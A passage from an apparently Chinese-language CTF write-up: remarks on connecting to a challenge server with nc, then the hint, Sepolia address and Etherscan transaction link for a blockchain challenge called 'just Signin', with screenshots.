一般nc连接第一次成功可能性比较大(可能刚初始化)

![image-20241005021047128](https://oss.n0o0b.com/img/202410050210241.png)

中间还爆出过这个，可能是对结果进行检测过滤吧

![屏幕截图 2024-10-05 012541](https://oss.n0o0b.com/img/202410050213919.png)

## 区块链

### just Signin

> 赶时间出的，非预期做起来会很简单
>
> Sepolia Address: 0x3948DF4C50B1671eaa6b22876Ea746899a6916C1
>
> What is a Blockchain Explorer? Focus on **input data**

[Sepolia Transaction Hash (Txhash) Details | Etherscan](https://sepolia.etherscan.io/tx/0x6eecaac890aa62168ffeace10f9acc38137ef1a1b6e3e475f57d9d52e8be6123)

*bytecode*

![image-20241006203501613](https://oss.n0o0b.com/img/202410062035720.png)
